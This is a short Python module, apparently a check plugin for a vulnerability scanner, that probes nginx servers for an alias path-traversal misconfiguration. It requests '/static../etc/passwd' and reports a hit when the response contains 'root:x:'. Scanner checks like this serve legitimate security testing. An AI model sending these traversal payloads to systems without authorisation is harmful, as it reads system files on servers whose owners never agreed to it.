"""nginx alias traversal via merge-slash (misconfig class, no CVE claimed)."""
import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from base import AttackModule, Result

class CveNginxMergeSlash(AttackModule):
    name = "cve_verify_nginx_merge_slash"; cve = None; severity = "high"
    applies_to = ("nginx",); kind = "http"
    def check(self, target, session):
        base = target.rstrip("/")
        for p in ("/static../etc/passwd", "/static/../etc/passwd"):
            st, _h, body = session.get(base + p)
            if st == 200 and body and "root:x:" in body:
                return Result(module=self.name, target=target, confirmed=True, severity=self.severity,
                              evidence=f"nginx merge-slash traversal returned /etc/passwd via {p}")
        return Result(module=self.name, target=target, confirmed=False, severity=self.severity,
                      evidence="no merge-slash traversal")
